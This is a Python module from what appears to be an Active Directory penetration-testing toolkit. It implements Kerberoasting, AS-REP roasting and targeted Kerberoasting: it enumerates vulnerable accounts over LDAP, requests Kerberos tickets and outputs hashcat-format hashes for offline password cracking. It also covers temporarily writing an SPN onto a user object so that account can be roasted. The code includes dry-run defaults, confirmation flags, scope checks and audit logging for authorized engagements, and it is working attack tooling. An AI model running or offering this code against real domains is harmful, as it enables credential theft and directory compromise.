"""Kerberoast, AS-REP roast and targeted kerberoast operations.

The roasting helpers only request Kerberos tickets — no password is ever
cracked here. Hashes are emitted in hashcat / John the Ripper format for the
operator to attack offline in an authorized engagement.

Targeted kerberoast writes a temporary SPN to a user object through an
LDAP write session, requests the ticket and always removes the SPN again.
Writes require ``confirm`` and ``run`` in addition to the session write guard.
"""
from __future__ import annotations

import base64
import datetime as _dt
import logging
import re
from dataclasses import dataclass, field
from typing import Any

from .exploit import SafetyError, validate_password, validate_scope_dn, validate_spn
from .kerberos import (
    NotRoastableError,
    KerberosClientError,
    format_tgs_hash,
    normalize_kdc,
    request_asrep_hash,
    request_tgs,
    request_tgt,
)
from .ldap_session import LDAPSession, _escape_filter
from .security_descriptor import sid_to_str

log = logging.getLogger("adreach.roast")

UF_ACCOUNTDISABLE = 0x0002
UF_DONT_REQUIRE_PREAUTH = 0x00400000


@dataclass
class RoastTarget:
    dn: str
    sam: str
    sid: str = ""
    spns: list[str] = field(default_factory=list)
    uac: int = 0
    description: str = ""
    enc_types: int = 0

    @property
    def disabled(self) -> bool:
        return bool(self.uac & UF_ACCOUNTDISABLE)

    @property
    def preauth_not_required(self) -> bool:
        return bool(self.uac & UF_DONT_REQUIRE_PREAUTH)

    def to_dict(self) -> dict[str, Any]:
        return {
            "dn": self.dn,
            "sam": self.sam,
            "sid": self.sid,
            "spns": sorted(self.spns),
            "user_account_control": self.uac,
            "disabled": self.disabled,
            "preauth_not_required": self.preauth_not_required,
            "description": self.description,
            "supported_encryption_types": self.enc_types,
        }


def _first(raw: Any) -> Any:
    if isinstance(raw, list):
        return raw[0] if raw else None
    return raw


def _values(raw: Any) -> list[str]:
    if raw is None:
        return []
    if isinstance(raw, list):
        return [str(v) for v in raw if v is not None]
    return [str(raw)]


def _parse_target(entry: Any) -> RoastTarget:
    attrs = dict(getattr(entry, "entry_attributes_as_dict", {}) or {})
    sam = _first(attrs.get("sAMAccountName")) or ""
    if isinstance(sam, bytes):
        sam = sam.decode("utf-8", "ignore")
    raw_sid = _first(attrs.get("objectSid"))
    sid = sid_to_str(bytes(raw_sid)) if isinstance(raw_sid, (bytes, bytearray)) else str(raw_sid or "")
    uac_raw = _first(attrs.get("userAccountControl")) or 0
    try:
        uac = int(uac_raw)
    except (TypeError, ValueError):
        uac = 0
    enc_raw = _first(attrs.get("msDS-SupportedEncryptionTypes")) or 0
    try:
        enc_types = int(enc_raw)
    except (TypeError, ValueError):
        enc_types = 0
    desc = _first(attrs.get("description")) or ""
    if isinstance(desc, bytes):
        desc = desc.decode("utf-8", "ignore")
    return RoastTarget(
        dn=str(getattr(entry, "entry_dn", "")),
        sam=str(sam),
        sid=sid,
        spns=_values(attrs.get("servicePrincipalName")),
        uac=uac,
        description=str(desc),
        enc_types=enc_types,
    )


def find_kerberoastable_users(session: LDAPSession, base_dn: str) -> list[RoastTarget]:
    """Enumerate enabled non-computer users that hold at least one SPN."""
    entries = session.search(
        "(&(objectClass=user)(!(objectClass=computer))(servicePrincipalName=*))",
        base=base_dn,
        attributes=[
            "sAMAccountName",
            "servicePrincipalName",
            "objectSid",
            "userAccountControl",
            "description",
            "msDS-SupportedEncryptionTypes",
        ],
    )
    out: list[RoastTarget] = []
    for entry in entries:
        target = _parse_target(entry)
        if not target.sam or target.sam.lower() == "krbtgt" or target.disabled:
            continue
        target.spns = [s for s in target.spns if s.strip()]
        if target.spns:
            out.append(target)
    out.sort(key=lambda t: t.sam.lower())
    return out


def find_asrep_roastable_users(session: LDAPSession, base_dn: str) -> list[RoastTarget]:
    """Enumerate enabled users whose UAC has DONT_REQUIRE_PREAUTH set.

    Filtering is done client-side so it works identically on Samba and AD
    deployments where the bitwise matching rule is not exposed.
    """
    entries = session.search(
        "(&(objectClass=user)(!(objectClass=computer)))",
        base=base_dn,
        attributes=[
            "sAMAccountName",
            "servicePrincipalName",
            "objectSid",
            "userAccountControl",
            "description",
            "msDS-SupportedEncryptionTypes",
        ],
    )
    out: list[RoastTarget] = []
    for entry in entries:
        target = _parse_target(entry)
        if not target.sam or target.sam.lower() == "krbtgt" or target.disabled:
            continue
        if not target.preauth_not_required:
            continue
        out.append(target)
    out.sort(key=lambda t: t.sam.lower())
    return out


def roast_kerberoastable(
    tgt: Any, target: RoastTarget, *, spn: str | None = None
) -> list[dict[str, Any]]:
    """Request a TGS for each SPN of ``target`` and return formatted hashes."""
    results: list[dict[str, Any]] = []
    candidates = [spn] if spn else target.spns
    for candidate in candidates:
        validate_spn(candidate)
        try:
            ticket = request_tgs(tgt, candidate)
            roast_hash = format_tgs_hash(ticket, target.sam, candidate)
        except KerberosClientError as exc:
            results.append(
                {"account": target.sam, "spn": candidate, "hash": "", "error": str(exc)}
            )
            continue
        results.append(
            {
                "account": target.sam,
                "spn": candidate,
                "etype": ticket.etype,
                "hash": roast_hash,
                "error": "",
            }
        )
    return results


def roast_asrep(realm: str, kdc: str, target: RoastTarget) -> dict[str, Any]:
    """Send an unauthenticated AS-REQ for one AS-REP-roastable account."""
    try:
        roast_hash = request_asrep_hash(target.sam, realm, kdc)
    except NotRoastableError as exc:
        return {"account": target.sam, "hash": "", "error": str(exc)}
    return {"account": target.sam, "hash": roast_hash, "error": ""}


@dataclass
class TargetedRoastResult:
    action: str
    target_dn: str
    target_sam: str
    spn: str
    executed: bool = False
    success: bool = False
    output: str = ""
    hash: str = ""
    audit: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "action": self.action,
            "target_dn": self.target_dn,
            "target_sam": self.target_sam,
            "spn": self.spn,
            "executed": self.executed,
            "success": self.success,
            "output": self.output,
            "hash": self.hash,
            "audit": self.audit,
        }


class TargetedKerberoast:
    """Add a temporary SPN via GenericWrite/GenericAll, roast, then restore.

    Dry-run is the default. The SPN is only written when both ``confirm`` and
    ``run`` are true and the LDAP session has ``allow_writes`` enabled.
    """

    def __init__(
        self,
        session: LDAPSession,
        base_dn: str,
        *,
        confirm: bool = False,
        run: bool = False,
        operator: str = "unknown",
        realm: str = "",
        kdc: str = "",
    ):
        self.session = session
        self.base_dn = base_dn or session.base_dn
        self.confirm = confirm
        self.run = run
        self.operator = operator
        self.realm = (realm or self.realm_from_base(self.base_dn)).upper()
        self.kdc = kdc
        self.audit: list[dict[str, Any]] = []

    @staticmethod
    def realm_from_base(base_dn: str) -> str:
        parts = [p.split("=", 1)[1] for p in base_dn.split(",") if p.strip().lower().startswith("dc=")]
        return ".".join(parts).upper() if parts else "DOMAIN.LOCAL"

    def _record(self, result: TargetedRoastResult, note: str) -> None:
        entry = {
            "ts": _dt.datetime.now(_dt.timezone.utc).isoformat(),
            "operator": self.operator,
            "action": "targeted_kerberoast",
            "target_dn": result.target_dn,
            "target_sam": result.target_sam,
            "spn": result.spn,
            "executed": result.executed,
            "success": result.success,
            "note": note,
        }
        self.audit.append(entry)
        result.audit = entry

    def _kerberos_actor(self, actor_username: str) -> str:
        """Normalize a bind identity (DN / UPN / DOMAIN\\user) to a Kerberos principal."""
        text = (actor_username or "").strip()
        if "=" in text and "," in text:
            entry = self.session.read_entry(text, ["sAMAccountName"]) or {}
            raw = _first(entry.get("sAMAccountName"))
            if isinstance(raw, bytes):
                raw = raw.decode("utf-8", "ignore")
            if raw:
                return str(raw)
            text = text.split(",", 1)[0].split("=", 1)[-1]
        if "\\" in text:
            text = text.split("\\", 1)[1]
        if "@" in text:
            text = text.split("@", 1)[0]
        return text

    def execute(
        self,
        target_identifier: str,
        spn: str,
        *,
        actor_username: str = "",
        actor_password: str | None = None,
    ) -> TargetedRoastResult:
        spn = validate_spn(spn.strip())
        target_dn = self.session.resolve_dn(target_identifier)
        if not target_dn:
            raise SafetyError(f"target {target_identifier!r} not found in directory")
        if not validate_scope_dn(target_dn, self.base_dn):
            raise SafetyError(f"target {target_dn} is outside the authorized base DN")

        entries = self.session.search(
            "(distinguishedName=%s)" % _escape_filter(target_dn),
            base=self.base_dn,
            attributes=["sAMAccountName", "servicePrincipalName", "objectClass"],
            size_limit=1,
        )
        if not entries:
            raise SafetyError(f"target {target_dn} could not be read")
        attrs = dict(entries[0].entry_attributes_as_dict or {})
        sam = str(_first(attrs.get("sAMAccountName")) or target_identifier)
        classes = [str(c).lower() for c in _values(attrs.get("objectClass"))]
        if "computer" in classes or sam.endswith("$"):
            raise SafetyError("targeted kerberoast requires a user target, not a computer")
        existing = _values(attrs.get("servicePrincipalName"))
        spn_already_present = any(s.lower() == spn.lower() for s in existing)

        result = TargetedRoastResult(
            action="targeted_kerberoast",
            target_dn=target_dn,
            target_sam=sam,
            spn=spn,
        )

        # Dry-run and unconfirmed invocations never touch the directory.
        if not (self.confirm and self.run):
            result.output = (
                f"[dry-run] add temporary SPN {spn!r} to {target_dn} "
                f"(already present: {spn_already_present}), request TGS, then "
                f"{'keep existing SPN' if spn_already_present else 'remove the temporary SPN'}"
            )
            self._record(result, "dry-run")
            return result

        if not self.session.allow_writes:
            result.output = "write guard blocked execution: session is read-only"
            self._record(result, "write-guard")
            return result

        if not actor_username or not actor_password:
            result.output = "actor credentials required to request the TGT/TGS"
            self._record(result, "missing-credentials")
            return result
        try:
            validate_password(actor_password)
        except SafetyError as exc:
            result.output = f"blocked: {exc}"
            self._record(result, "invalid-credentials")
            return result

        kdc = normalize_kdc(self.kdc or getattr(self.session, "server_url", ""))
        if not kdc:
            result.output = "KDC host required (--kdc or --server)"
            self._record(result, "missing-kdc")
            return result

        backup_b64 = base64.b64encode(
            ("\n".join(existing)).encode("utf-8")
        ).decode() if existing else ""
        added = False
        restored = True
        try:
            if not spn_already_present:
                if not self.session.add_spn(target_dn, spn):
                    result.output = f"failed to add SPN {spn} to {target_dn}"
                    result.executed = True
                    self._record(result, "add-spn-failed")
                    return result
                added = True
            tgt = request_tgt(
                self._kerberos_actor(actor_username), self.realm, kdc, password=actor_password
            )
            ticket = request_tgs(tgt, spn)
            result.hash = format_tgs_hash(ticket, sam, spn)
            result.executed = True
            result.success = True
            result.output = f"roasted {sam} via temporary SPN {spn}"
            note = "roasted"
        except (KerberosClientError, SafetyError) as exc:
            result.executed = True
            result.success = False
            result.output = f"error: {exc}"
            note = "error"
        finally:
            if added:
                try:
                    restored = self.session.remove_spn(target_dn, spn)
                except Exception:  # pragma: no cover - network error during cleanup
                    restored = False
                if not restored:
                    result.output += f"; WARNING: failed to remove temporary SPN {spn} (backup={backup_b64})"
        if added and restored:
            result.output += "; temporary SPN removed"
        self._record(result, note)
        return result
